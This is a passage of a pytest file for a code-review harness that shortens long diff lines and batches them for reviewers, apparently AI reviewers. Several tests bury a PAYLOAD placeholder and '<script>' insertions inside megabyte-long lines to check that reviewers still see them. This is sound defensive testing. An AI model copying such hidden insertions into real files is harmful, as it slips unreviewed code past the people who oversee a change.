    assert [paths for paths, _ in batches] == [[path], ["test_page.py"]]
    assert not complete and batches[0][1].endswith(CUT)
    assert (size["truncated"], size["omitted"]) == (1, 0)
    (stage,) = stages(result)
    assert (stage["diff_chars"], stage["diff_truncated"]) == (size["chars"], 1)
    assert len(packets) == 2 and sum(CUT in packet for packet in packets) == 1
    assert all(MARKER.fullmatch(mark) for packet in packets for mark in ANY_MARKER.findall(packet))
    # all of the diff, in a packet that git's own text of it is one character too long for
    tight = cut(root, base, head)
    ((paths, text),), whole = capture.review_diff_batches(root, base, head, **tight)
    plain = raw(root, base, head, path, "test_page.py")
    if shortened:
        # what changed is whole in it, and every count in it stands for text that the other side
        # of its line has too
        assert whole and changed in text
        assert only_unchanged_text_is_left_out(text, plain) == shortened
        assert size["long_lines"] == {path: shortened} and len(text) < len(plain)
        assert long_line_notes(result) == [long_lines_note("diff", **{path: shortened})]
    else:  # nothing to leave out: the diff, its size and its notes are those of before #426
        assert not whole and paths == [path] and changed in text
        assert text.endswith(f"\n\n{raw(root, base, head, path)}")
        assert size == dict(chars=len(plain), truncated=1, omitted=0)
        assert long_line_notes(result) == [] and "[line shortened" not in "".join(packets)


def test_a_change_still_too_large_without_its_unchanged_text_is_still_partial(repo):  # noqa: F811
    root = repo["repo"]
    rows = [numbered(8000, chr(ord("a") + i)) for i in range(30)]
    commit(root, {"table.txt": "".join(f"{row}\n" for row in rows)})
    edited = [f"{row[:3000]}{'#' * 2000}{row[5000:]}" for row in rows]
    base, head = commit(root, {"table.txt": "".join(f"{row}\n" for row in edited)})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    # each of the 60 lines keeps the 2000 characters that changed and 200 around them
    assert not complete and paths == ["table.txt"] and text.endswith(CUT)
    assert size["long_lines"] == {"table.txt": 60}
    assert (size["truncated"], size["omitted"]) == (1, 0) and 2 * LIMIT < size["chars"] < 3 * LIMIT
    around = f"{left_out(2800)}%s{left_out(2800)}"
    assert f"\n-{around % rows[0][2800:5200]}\n" in text
    assert capture.review_diff(root, base, head)[1] is False
    ((_, text),), _ = capture.review_diff_batches(root, base, head, **cut(root, base, head))
    assert f"\n+{around % edited[29][2800:5200]}\n" in text
    assert only_unchanged_text_is_left_out(text, raw(root, base, head, "table.txt")) == 60


def latin(length, letter):
    """One line that is not UTF-8: its `letter` is a byte that is no text."""
    row = numbered(length, ",")
    return f"{row[:3000]}caf{letter} = allow{row[3000:]}\n".encode("latin-1")


def test_every_character_left_out_is_the_same_in_the_bytes_of_the_other_line(repo):  # noqa: F811
    root = repo["repo"]
    rng = random.Random(426)
    plain_letters, wide_letters = "abcdefgh", "aé€\U0001d11e\ufffd"

    def text(length, letters):
        return "".join(rng.choices(letters, k=length))

    def edited(line, letters):
        for _ in range(rng.randint(1, 3)):  # each replaces, removes or inserts a stretch
            at, gone = rng.randrange(len(line)), rng.choice((0, 1, 40, 9000))
            line = line[:at] + text(rng.choice((1, 40, 9000)), letters) + line[at + gone :]
        return line

    def swapped(line, at, new):
        return line[:at] + new + line[at + len(new) :]

    row, big, other = numbered(6000, ","), megabyte(3), megabyte(4)
    twice = swapped(swapped(big, 100_000, "<b>"), 900_000, "<i>")
    files = {  # name: (the file before, the file after); None is no file
        "longer.txt": (f"{row}\n", f"{row}{text(300, plain_letters)}\n"),
        "cut.txt": (f"{row}\n", f"{row[:3000]}\n"),
        "equal.txt": (row, f"{row}\n"),  # two equal lines: the file gains its last newline
        "new.txt": (None, f"{other[:6000]}\n"),
        "gone.txt": (f"{row}\n", None),
        "nothing.txt": (f"{row}\n", f"{numbered(6000, ';')}\n"),
        "big-once.txt": (f"{big}\n", f"{swapped(big, 500_000, PAYLOAD)}\n"),
        "big-twice.txt": (f"{big}\n", f"{twice}\n"),
        "big-equal.txt": (big, f"{big}\n"),
        "big-other.txt": (f"{big}\n", f"{other}\n"),
        "big-new.txt": (None, f"{other}\n"),
    }
    # one character changed in the middle of lines just under and over the longest line that is
    # left as it is
    for n in range(1998, 2004):
        files[f"at{n}.txt"] = f"{row[:n]}\n", f"{swapped(row[:n], 1000, '#')}\n"
    for n in range(24):  # one line, edited
        letters = (plain_letters, wide_letters)[n % 2]
        line = text(rng.choice((1990, 2010, 2400, 40_000)), letters)
        files[f"edit{n}.txt"] = f"{line}\n", f"{edited(line, letters)}\n"
    for n in range(8):  # six long lines: some are edited, one comes for another, in any order
        letters = (plain_letters, wide_letters)[n % 2]
        lines = [text(rng.choice((2500, 9000, 30_000)), letters) for _ in range(6)]
        after = [edited(line, letters) if rng.random() < 0.7 else line for line in lines]
        after[rng.randrange(6)] = text(5000, letters)
        rng.shuffle(after)
        files[f"lines{n}.txt"] = tuple("".join(f"{ln}\n" for ln in side) for side in (lines, after))
    page = row.encode()
    not_text = {  # bytes that are no text: in a line and its other side, or in a line beside them
        "latin.txt": (latin(6000, "é"), latin(6000, "è")),
        "latin-edit.txt": (latin(6000, "é"), latin(6000, "è").replace(b"0000100,", b"<script>")),
        "latin-line.txt": (b"caf\xe9\n" + page + b"X\n", b"caf\xe9\n" + page + b"Y\n"),
        "big-bytes.txt": (
            big[:1000].encode() + b"\xff" + big[1000:].encode() + b"\n",
            big[:1000].encode() + b"\xfe" + big[1000:].encode() + b"!\n",
        ),
    }
    files |= not_text
    commit(root, {name: before for name, (before, _) in files.items() if before is not None})
    base, head = commit(
        root,
        {name: after for name, (_, after) in files.items() if after is not None},
        [name for name, (_, after) in files.items() if after is None],
    )
    # the whole diff in one packet that git's own text of it does not fit: one part for each file
    ((paths, shown),), complete = capture.review_diff_batches(
        root, base, head, **cut(root, base, head)
    )
    assert complete and sorted(paths) == sorted(files)
    parts = dict(zip(paths, re.split(r"(?m)^(?=diff --git )", shown)[1:], strict=True))
    shortened = {}
    for path, part in parts.items():
        try:
            plain = git_diff(root, base, head, path).decode()
        except UnicodeDecodeError:  # nothing is known to be the same in bytes that are no text
            assert part == raw(root, base, head, path)
            shortened[path] = None
            continue
        # equal text is equal bytes here, and all of this file that changed is in `part`
        shortened[path] = only_unchanged_text_is_left_out(part, plain)
        assert (shortened[path] == 0) == (part == plain)
    assert {path for path, lines in shortened.items() if lines is None} == set(not_text)
    assert [shortened[f"at{n}.txt"] for n in range(1998, 2004)] == [0, 0, 0, 2, 2, 2]
    for name in ("longer", "cut", "equal", "big-once", "big-twice", "big-equal"):
        assert shortened[f"{name}.txt"] == 2
    for name in ("new", "gone", "nothing", "big-other", "big-new"):
        assert shortened[f"{name}.txt"] == 0
    # and so are random lines, whatever their letters
    for kind, count, least in (("edit", 24, 12), ("lines", 8, 12)):
        for odd in (0, 1):
            assert sum(shortened[f"{kind}{n}.txt"] for n in range(odd, count, 2)) >= least
    assert f"{big[499_800:500_000]}{PAYLOAD}" in parts["big-once.txt"]
    assert f"<b>{big[100_003:900_000]}<i>" in parts["big-twice.txt"]


def test_a_diff_with_bytes_that_are_no_text_is_as_git_wrote_it(repo):  # noqa: F811
    root = repo["repo"]
    row = numbered(6000, ",")
    # two lines that differ in one such byte: git's diff of them decodes to two equal lines,
    # which are not unchanged
    commit(root, {"latin.txt": latin(6000, "é"), "page.html": f"{row}X{row}\n"})
    base, head = commit(root, {"latin.txt": latin(6000, "è")})
    line = latin(6000, "é").decode("utf-8", "replace")
    assert len(line) == 6013 and line.count("\ufffd") == 1
    plain = raw(root, base, head, "latin.txt")
    assert plain.endswith(f"\n@@ -1 +1 @@\n-{line}+{line}")
    # so nothing is left out of them in a diff that is cut: it is cut as git wrote it
    size, tight = {}, cut(root, base, head)
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size, **tight)
    assert not complete and size == dict(chars=len(plain), truncated=1, omitted=0)
    assert plain[:12_000] in text and text.endswith(CUT) and "[line shortened" not in text
    assert capture.review_diff(root, base, head, tight["limit"]) == (
        f"{plain[: tight['limit']]}{CUT}",
        False,
    )
    # nor is anything left out where they differ elsewhere too, while a file beside them that is
    # text is shown without its unchanged text
    edited = latin(6000, "è").replace(b"0000100,", b"<script>")
    base, head = commit(root, {"latin.txt": edited, "page.html": f"{row}Y{row}\n"})
    tight = cut(root, base, head)
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size, **tight)
    assert complete and paths == ["latin.txt", "page.html"]
    assert text.startswith(raw(root, base, head, "latin.txt")) and text.count("<script>") == 1
    assert text.endswith(f"\n+{left_out(5800)}{row[-200:]}Y{row[:200]}{left_out(5800)}\n")
    assert size["long_lines"] == {"page.html": 2}
    assert capture.review_diff(root, base, head, tight["limit"]) == (text, True)
    # and a megabyte line with such a byte is cut as it was before #426
    big = megabyte(3).encode()
    commit(root, {"big.txt": big[:1000] + b"\xff" + big[1000:] + b"\n"})
    base, head = commit(root, {"big.txt": big[:1000] + b"\xfe" + big[1000:] + b"!\n"})
    plain = raw(root, base, head, "big.txt")
    ((_, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert not complete and size == dict(chars=len(plain), truncated=1, omitted=0)
    assert plain[:50_000] in text and text.endswith(CUT)
    assert capture.review_diff(root, base, head) == (f"{plain[:LIMIT]}{CUT}", False)


def test_a_replacement_character_that_is_in_the_text_is_text(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(5000, ","), numbered(7000, ";")
    # a minified script holds one as it is: the file is UTF-8, and its lines are shortened
    start, end = f"{start[:3000]}\ufffd{start[3000:]}", f"{end[:3000]}\ufffd{end[3000:]}"
    commit(root, {"page.html": f"{start}OLD{end}\n"})
    base, head = commit(root, {"page.html": f"{start}NEW{end}\n"})
    size = {}
    ((_, text),), complete = capture.review_diff_batches(
        root, base, head, size=size, **cut(root, base, head)
    )
    around = f"{left_out(4801)}{start[-200:]}%s{end[:200]}{left_out(6801)}"
    assert text.endswith(f"\n@@ -1 +1 @@\n-{around % 'OLD'}\n+{around % 'NEW'}\n")
    assert complete and size["long_lines"] == {"page.html": 2}
    # and it is shown as it is where it is near what changed
    base, head = commit(root, {"page.html": f"{start[:3001]}!{start[3002:]}NEW{end}\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, **cut(root, base, head))
    lead = f"{left_out(2801)}{start[2801:3001]}"
    assert f"\n+{lead}!{start[3002:3202]}{left_out(1799 + 3 + 7001)}\n" in text


def test_a_marker_quoted_in_a_finding_does_not_make_it_unverified(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(3000, ","), numbered(3000, ";")
    commit(root, {"page.html": f"{start}<old>{end}\n"})
    base, head = commit(root, {"page.html": f"{start}<script>{end}\n"})
    ((_, text),), _ = capture.review_diff_batches(root, base, head, **cut(root, base, head))
    marker = left_out(2801)
    assert set(ANY_MARKER.findall(text)) == {marker}
    problem = f"the added line has <script> after {marker}; that runs code"
    found = dict(kind="risk", where="page.html:1", problem=problem, fix="Drop the script.")
    reply = json.dumps(dict(verdict="REQUEST_CHANGES", findings=[found]))
    assert review.parse(reply) == (
        "REQUEST_CHANGES",
        [dict(kind="risk", text=f"page.html:1: {problem} Fix: Drop the script.")],
    )
    assert review.unverified(reply) == []


def test_ordinary_lines_and_files_reach_the_reviewer_byte_for_byte(repo):  # noqa: F811
    root = repo["repo"]
    wide = dict(old="k" * 1500 + "X" + "m" * 1499, new="k" * 1500 + "Y" + "m" * 1499)
    edge = dict(old="a" * capture.LONG_LINE, new="b" * capture.LONG_LINE)
    near = numbered(2104, ",")
    most = numbered(capture.LONG_LINE, ",")  # the longest line that is left as it is
    commit(
        root,
        {
            "bound.txt": f"{most}\n{most}.\n",
            "near.txt": f"{near[:210]}X{near[211:]}\n",
            "notes.txt": "one\ntwo\n\nthree\n",
            "wide.txt": f"first\n{edge['old']}\n{wide['old']}\nlast\n",
        },
    )
    base, head = commit(
        root,
        {
            "bound.txt": f"{most[:1000]}#{most[1001:]}\n{most[:1000]}#{most[1001:]}.\n",
            "near.txt": f"{near[:210]}Y{near[211:]}\n",
            "notes.txt": "one\n2\n\nthree\n",
            "wide.txt": f"1st\n{edge['new']}\n{wide['new']}\nlast\n",
        },
    )
    plain = raw(root, base, head, "bound.txt", "near.txt", "notes.txt", "wide.txt")
    # with one character changed in its middle, a line of the bound is whole and a line of one
    # character more is shown by that change
    for sign, mark in (("-", most[1000]), ("+", "#")):
        whole = f"{most[:1000]}{mark}{most[1001:]}"
        assert plain.count(f"\n{sign}{whole}\n{sign}{whole}.\n") == 1
        expected_over = f"{left_out(800)}{whole[800:1201]}{left_out(800)}"
        plain = plain.replace(f"\n{sign}{whole}.\n", f"\n{sign}{expected_over}\n")
    middle = "k" * 200 + "%s" + "m" * 200
    lead, tail = left_out(1300), left_out(1299)
    expected = plain.replace(f"-{wide['old']}\n", f"-{lead}{middle % 'X'}{tail}\n")
    expected = expected.replace(f"+{wide['new']}\n", f"+{lead}{middle % 'Y'}{tail}\n")
    # the ten unchanged characters before what is shown are shorter than a count of them
    for sign, mark in (("-", "X"), ("+", "Y")):
        expected = expected.replace(
            f"{sign}{near[:210]}{mark}{near[211:]}\n",
            f"{sign}{near[:210]}{mark}{near[211:411]}{left_out(1693)}\n",
        )
    # in a diff that would be cut, only the long lines differ from git's own: the other file, the
    # headers, the short lines of the same hunk and a line of exactly the bound are untouched
    size, tight = {}, cut(root, base, head)
    assert capture.review_diff_batches(root, base, head, size=size, **tight) == (
        [(["bound.txt", "near.txt", "notes.txt", "wide.txt"], expected)],
        True,
    )
    assert f"\n-first\n-{edge['old']}\n" in expected and expected.count("[line shortened") == 10
    assert size["long_lines"] == {"bound.txt": 2, "near.txt": 2, "wide.txt": 2}
    assert capture.review_diff(root, base, head, tight["limit"]) == (expected, True)
    # a change without a long line is git's diff, and its size says nothing of long lines, not
    # even of the ones of the diff the same `size` held before
    base, head = commit(root, {"notes.txt": "one\n2\n\n3\n", "edge.txt": f"{edge['old']}\n"})
    plain = raw(root, base, head, "edge.txt", "notes.txt")
    assert capture.review_diff_batches(root, base, head, size=size) == (
        [(["edge.txt", "notes.txt"], plain)],
        True,
    )
    assert size == dict(chars=len(plain), truncated=0, omitted=0)


def long_change(folder=None):
    """Long lines with nothing unchanged to leave out, each with a call in it that a reviewer has
    to see: one added to a module, one edited at both of its ends, and one of more than half a
    packet that is all of a new file."""
    pad, rest = numbered(4000, ","), numbered(4000, ";")
    before = {"app.py": "import os\n", "wide.py": f'A = 1; B = "{pad}{rest}"; C = 2\n'}
    hosts = ", ".join(f'"host{i:02d}.example"' for i in range(22))
    added = f"ALLOWED = [{hosts}]; import subprocess; {PAYLOAD}; PAD = '{'p' * 2200}'"
    after = {
        "app.py": f"import os\n{added}\n",
        "wide.py": f'Z = 1; B = "{pad}{PAYLOAD}{rest}"; Y = 2\n',
        "new.json": f'{{"k": "{pad * 4}{PAYLOAD}{rest * 4}"}}\n',
    }
    return before, after, added


def test_long_lines_with_no_unchanged_text_to_leave_out_are_as_git_wrote_them(repo):  # noqa: F811
    root = repo["repo"]
    before, after, added = long_change()
    commit(root, before)
    base, head = commit(root, after)
    assert 2000 < len(added) < 3000 and LIMIT // 2 < len(after["new.json"]) < LIMIT
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert complete and paths == ["app.py", "wide.py", "new.json"]
    assert text == raw(root, base, head, *paths) and text.count(PAYLOAD) == 3
    assert size == dict(chars=len(text), truncated=0, omitted=0)
    assert capture.review_diff(root, base, head) == (text, True)
    # nor is anything left out of them in a diff that is cut
    tight = cut(root, base, head)
    ((paths, part),), complete = capture.review_diff_batches(root, base, head, size=size, **tight)
    assert not complete and paths == ["app.py", "wide.py"]
    assert part.endswith(f"\n\n{raw(root, base, head, *paths)}")
    assert size == dict(chars=len(text), truncated=0, omitted=1)
    assert capture.review_diff(root, base, head, tight["limit"]) == (f"{text[:-1]}{CUT}", False)


def test_a_run_on_such_long_lines_that_fit_gives_the_reviewer_all_of_them(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after, added = long_change()
    commit(repo["repo"], before)
    check = "def test_page():\n    assert open('new.json').read()\n"
    write_round(tmp_path, after | {"test_page.py": check})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    assert f"\n+{added}\n" in packet and f"\n+{after['wide.py']}" in packet
    assert f"\n+{after['new.json']}" in packet and "[line shortened" not in packet
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert not {"review_long_lines", "review_partial"} & codes(result)
    assert "diff_long_lines" not in stages(result)[0]


def test_long_lines_shown_whole_that_are_too_many_are_batched_and_cut_as_any_diff(repo):  # noqa: F811
    root = repo["repo"]
    # new one-line files that each fit a packet: nothing is left out of them, so they take the
    # batches their size takes
    rows = {f"row{i}.txt": numbered(45_000, "abcd"[i]) for i in range(4)}
    assert all(LIMIT // 2 < len(row) < LIMIT for row in rows.values())
    base, head = commit(root, {name: f"{row}\n" for name, row in rows.items()})
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [[name] for name in rows]
    for paths, text in batches:
        assert text.startswith("Whole change summary:\n")
        assert text.endswith(f"\n\n{raw(root, base, head, *paths)}")
    assert complete and size == dict(
        chars=len(raw(root, base, head, *rows)), truncated=0, omitted=0
    )
    # 200 such lines in one file are more than a batch holds: the diff is cut, and partial
    table = [numbered(2400, chr(ord("a") + i % 26)) for i in range(200)]
    base, head = commit(root, {"table.txt": "".join(f"{row}\n" for row in table)})
    plain = raw(root, base, head, "table.txt")
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert not complete and paths == ["table.txt"]
    assert size == dict(chars=len(plain), truncated=1, omitted=0)
    assert plain[:50_000] in text and text.endswith("\n[diff truncated: the rest was not shown]\n")
    assert capture.review_diff(root, base, head) == (
        f"{plain[: capture.DIFF_LIMIT]}\n[diff truncated: the rest was not shown]\n",
        False,
    )


def partly_shown():
    """(before, after): a file of ordinary lines over the limit, a long line edited at its end
    and a long line added."""
    row = numbered(2400, "a")
    before = {"one.txt": f"{row}\n"}
    after = tables(rates=4000) | {"one.txt": f"{row[:-1]}!\n", "two.txt": f"{row}\n"}
    return before, after, row


def test_a_file_of_ordinary_lines_over_the_limit_is_cut_beside_a_shortened_line(repo):  # noqa: F811
    root = repo["repo"]
    before, after, row = partly_shown()
    commit(root, before)
    base, head = commit(root, after)
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["rates.py"], ["one.txt", "two.txt"]]
    assert not complete and size["truncated"] == 1
    assert batches[0][1].endswith("\n[diff truncated: the rest was not shown]\n")
    lead = left_out(2199)
    assert f"\n-{lead}{row[2199:]}\n+{lead}{row[2199:-1]}!\n" in batches[1][1]
    # the added line has no other side: it is whole
    assert batches[1][1].endswith(f"\n+{row}\n")
    assert size["long_lines"] == {"one.txt": 2}


def test_a_review_that_was_cut_has_the_note_of_its_shortened_lines_once(
    repo,  # noqa: F811
    corrected,  # noqa: F811
):
    before, after, _ = partly_shown()
    commit(repo["repo"], before)
    # the first review is cut, so the recheck of the correction is given the whole diff again
    result, _ = corrected(after, tables(rates=4001))
    assert result["rounds"] == 2 and len(stages(result)) == 2
    assert result["status"] == "needs_attention" and "review_partial" in codes(result)
    assert long_line_notes(result) == [long_lines_note("diff", **{"one.txt": 2})]


def test_long_lines_of_a_file_in_no_batch_are_not_reported_as_shown(repo):  # noqa: F811
    root = repo["repo"]
    row = numbered(6000, ",")
    commit(root, {"z.html": f"{row}X{row}\n"})
    modules = tables(**{f"m{i}": 4000 for i in range(5)})
    base, head = commit(root, modules | {"z.html": f"{row}Y{row}\n"})
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["m0.py"], ["m1.py"], ["m2.py"], ["m3.py"]]
    assert not complete and (size["truncated"], size["omitted"]) == (4, 2)
    assert "long_lines" not in size
    # a batch holds one file with long lines and none holds the other: the first is counted
    commit(root, {"a.py": f'A = "{row}X{row}"\n'})
    modules = tables(**{f"n{i}": 4000 for i in range(3)})
    pages = {"a.py": f'A = "{row}Y{row}"\n', "z.html": f"{row}Z{row}\n"}
    batches, complete = capture.review_diff_batches(root, *commit(root, modules | pages), size=size)
    assert [paths for paths, _ in batches] == [["a.py"], ["n0.py"], ["n1.py"], ["n2.py"]]
    assert f"\n-{left_out(5805)}{row[-200:]}X{row[:200]}{left_out(5801)}\n" in batches[0][1]
    assert not complete and (size["truncated"], size["omitted"]) == (3, 1)
    assert size["long_lines"] == {"a.py": 2}
    # and the lines of the other are counted in a diff that shows them
    base, head = commit(root, {"z.html": f"{row}X{row}\n"})
    capture.review_diff_batches(root, base, head, size=size, **cut(root, base, head))
    assert size["long_lines"] == {"z.html": 2}


def test_a_moved_file_with_a_long_line_is_still_shown_as_a_move_with_its_edit(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(40_000, ","), numbered(40_000, ";")
    commit(root, {"old/page.html": f"<head>\n{start}one{end}\n<foot>\n"})
    (root / "new").mkdir()
    capture.git(root, "mv", "old/page.html", "new/page.html")
    base, head = commit(root, {"new/page.html": f"<head>\n{start}two{end}\n<foot>\n"})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert complete and paths == ["new/page.html"] and size["long_lines"] == {"new/page.html": 2}
    assert "\nrename from old/page.html\nrename to new/page.html\n" in text
    around = f"{left_out(39_800)}{start[-200:]}%s{end[:200]}"
    assert f"\n <head>\n-{around % 'one'}{left_out(39_800)}\n" in text
    assert f"\n+{around % 'two'}{left_out(39_800)}\n <foot>\n" in text


def test_the_recheck_of_a_correction_shows_its_long_lines_the_same_way(corrected):  # noqa: F811
    # a line that fits a packet when it is new, and that does not fit one twice: removed and added
    start, end = numbered(20_000, ","), numbered(20_000, ";")
    first, second = f"{start}<b>old</b>{end}", f"{start}<b>new and longer</b>{end}"
    assert len(first) < LIMIT < 2 * len(first)
    result, rechecks = corrected(
        tables(rates=2) | {"page.html": f"{first}\n"}, {"page.html": f"{second}\n"}
    )
    # the change was reviewed whole, so the recheck is of the correction alone, in one packet
    assert result["rounds"] == 2 and sorted(rechecks) == [(0, 0)]
    shown = correction(rechecks[0, 0])
    lead, tail = left_out(19_803), left_out(19_804)
    around = f"{lead}{start[-197:]}<b>%s</b>{end[:196]}{tail}"
    assert f"\n@@ -1 +1 @@\n-{around % 'old'}\n+{around % 'new and longer'}\n" in shown
    assert "[diff truncated" not in shown and "## Diff" not in rechecks[0, 0]
    assert result["status"] == "approved" and "review_partial" not in codes(result)
    # the line of the new file had no other side and was whole in the first review: the note is
    # of the correction, in the result and in the developer's line
    (detail,) = long_line_notes(result)
    assert detail == long_lines_note("correction", **{"page.html": 2})
    assert f"\nnote: review_long_lines ({detail}): Lines too long to read" in compact(result)
    first_review, recheck = stages(result)
    assert "diff_long_lines" not in first_review and first_review["diff_truncated"] == 0
    assert recheck["recheck"] and recheck["correction_truncated"] == 0
    assert recheck["correction_long_lines"] == {"page.html": 2}
    assert "diff_long_lines" not in recheck


MODULE = "def clamp(x):\n    return %s\n"
FOUND = dict(kind="risk", where="calc.py:2", problem="min is looked up anew.", fix="Compare.")


def writer_turns(monkeypatch, tmp_path, *turns):
    """The stand-in writer leaves the files of each of `turns` in the checkout, in that order,
    and the first also a test. The reviewers, in process, have a finding on a packet that shows a
    call of `min` added: their packets."""
    write_round(tmp_path, {"test_page.py": CHECK})
    for turn, files in enumerate(turns, 1):
        write_round(tmp_path, files, turn)
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    return reviewers_in_process(
        monkeypatch,
        lambda packet: says("REQUEST_CHANGES", FOUND) if "\n+    return min(" in packet else says(),
    )


def as_git_wrote_it(monkeypatch, root, base, head):
    """The batches of a diff before #426: with nothing left out of any line."""
    with monkeypatch.context() as patch:
        patch.setattr(capture, "_shorten", lambda chunk: (chunk, 0))
        return capture.review_diff_batches(root, base, head)


def continued(harness, monkeypatch, tmp_path, first, second=None):  # noqa: F811
    """`harness run --rounds 1`, whose writer leaves the files `first` and a module on which the
    reviewer has a finding, and then `harness run --continue`, whose writer corrects the module
    and leaves the files `second`: (the first result, its review packets, the exit code of the
    second, its result, its packets)."""
    packets = writer_turns(
        monkeypatch,
        tmp_path,
        first | {"calc.py": MODULE % "min(x, 10)"},
        (second or {}) | {"calc.py": MODULE % "x if x < 10 else 10"},
    )
    assert harness["run"]("--rounds", "1") == 2
    first, before = harness["result"](), list(packets)
    assert first["review"] == "REQUEST_CHANGES" and len(first["open_findings"]) == 1
    code = harness["run"]("--continue")
    result = harness["result"]()
    assert result["continued_from"] == first["attempt"]
    return first, before, code, result, packets[len(before) :]


def test_a_continued_attempt_reviews_again_a_change_that_was_cut(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    row = megabyte(5)
    page = f"{row[:500_000]}{PAYLOAD}{row[500_000:]}\n"
    first, before, code, result, after = continued(
        harness, monkeypatch, tmp_path, {"page.html": page}
    )
    # no packet holds the line of the new file, and nothing of it is left out: both attempts
    # review the whole diff, cut, and neither ends approved
    assert len(before) == len(after) == 3 and "[line shortened" not in "".join(before + after)
    plain = raw(
        harness["repo"], result["base"], result["commit"], "calc.py", "page.html", "test_page.py"
    )
    assert len(plain) > 1_000_000 and code == 2
    for attempt, verdict in ((first, "REQUEST_CHANGES"), (result, "APPROVE")):
        assert (attempt["review"], attempt["status"]) == (verdict, "needs_attention")
        assert "review_partial" in codes(attempt) and long_line_notes(attempt) == []
        (stage,) = stages(attempt)
        assert not stage["recheck"] and stage["diff_truncated"] == 1
    assert stage["diff_chars"] == len(plain)


def test_a_continued_attempt_after_lines_without_their_unchanged_text_is_of_the_correction(
    harness,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    row = megabyte(5)
    commit(harness["repo"], {"page.html": f"{row}\n"})
    page = f"{row[:500_000]}{PAYLOAD}{row[500_000:]}\n"
    first, before, code, result, after = continued(
        harness, monkeypatch, tmp_path, {"page.html": page}
    )
    # the first attempt's reviewer got all that changed in the line, in a review that was whole
    (packet,) = before
    assert f"\n+{left_out(499_800)}{row[499_800:500_000]}{PAYLOAD}{row[500_000:500_200]}" in packet
    assert "review_partial" not in codes(first)
    assert long_line_notes(first) == [long_lines_note("diff", **{"page.html": 2})]
    # as git wrote it the change would still be cut: the continued attempt shows the correction
    # alone, as after any whole review
    (packet,) = after
    assert "+    return x if x < 10 else 10\n" in packet and "## Diff" not in packet
    assert code == 0 and (result["review"], result["status"]) == ("APPROVE", "approved")
    (stage,) = stages(result)
    assert stage["recheck"] and stage["correction_truncated"] == 0


def test_a_recheck_after_lines_without_their_unchanged_text_is_given_a_change_that_now_fits(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    root = repo["repo"]
    before, after = pages(5)
    back = {name: before[name] for name in list(before)[3:]}
    commit(root, before)
    packets = writer_turns(
        monkeypatch,
        tmp_path,
        after | {"calc.py": MODULE % "min(x, 10)"},
        {"calc.py": MODULE % "min(10, x)"},
        back | {"calc.py": MODULE % "x if x < 10 else 10"},
    )
    result = execute(repo, rounds=3)[2].execute()
    base, head = result["base"], result["commit"]
    first, second, third = stages(result)
    assert [stage["batches"] for stage in (first, second, third)] == [1, 1, 3]
    one, two, *three = packets
    # as git wrote it the change was more than the packets hold, so it was cut before #426, and
    # the next review was given all of it again. Now it is whole in one packet without the
    # unchanged text of its lines
    assert first["diff_long_lines"] == dict.fromkeys(after, 2) and first["diff_truncated"] == 0
    assert all(by_its_edit(line) in one for line in after.values())
    # the first correction leaves the change as large: its recheck is of the correction alone
    assert second["recheck"] and "diff_chars" not in second and "## Diff" not in two
    assert "\n+    return min(10, x)\n" in correction(two)
    # the second one puts two of the pages back, and the packets hold the rest as git wrote it:
    # the reviewers get what they got before #426, each a batch of the change with its lines
    # whole and under it a batch of the correction, taken in turn
    whole, complete = as_git_wrote_it(monkeypatch, root, base, head)
    assert complete and [paths for paths, _ in whole] == [
        ["calc.py", "page0.html"],
        ["page1.html"],
        ["page2.html", "test_page.py"],
    ]
    assert all(sum(text in packet for packet in three) == 1 for _, text in whole)
    assert "[line shortened" not in "".join(three)
    undone = [f"\n-{after[name]}+{before[name]}" for name in back]
    shown = [[text in correction(packet) for text in undone] for packet in three]
    assert sorted(shown) == [[False, True], [True, False], [True, False]]
    assert not third["recheck"] and third["diff_chars"] == sum(
        len(raw(root, base, head, *paths)) for paths, _ in whole
    )
    assert not {"diff_long_lines", "correction_long_lines"} & set(third)
    assert (third["diff_truncated"], third["diff_omitted"]) == (0, 0)
    assert result["rounds"] == 3 and (result["review"], result["status"]) == ("APPROVE", "approved")
    assert "review_partial" not in codes(result)
    assert long_line_notes(result) == [long_lines_note("diff", **dict.fromkeys(after, 2))]


FAILING = "def test_page():\n    assert False\n"
# how `harness run` ends: its exit code, the review and the status
OPEN = (2, "REQUEST_CHANGES", "needs_attention")
APPROVED = (0, "APPROVE", "approved")


def finds():
    return says("REQUEST_CHANGES", FOUND)


def no_verdict():
    return "Looks fine to me."


def fails():
    raise Stop("writer_failed", "overloaded")


def steady(packet):
    """A packet without what every run has its own of: the id of the capture in the heading of
    its repository context, and the time pytest took where a finding quotes its last line."""
    packet = re.sub(
        r"(?<=^## Repository context from Harness \(commit )\w+", "", packet, flags=re.M
    )
    return re.sub(r"(?<= in )[\d.]+(?=s$)", "", packet, flags=re.M)


def attempts(h, monkeypatch, rounds, answers, *steps, shorten=True):
    """`harness run` on the task of `h` with the flags of each of `steps` in turn. The stand-in
    writer leaves the files under `rounds` in the checkout, turn by turn, and the reviewers of what
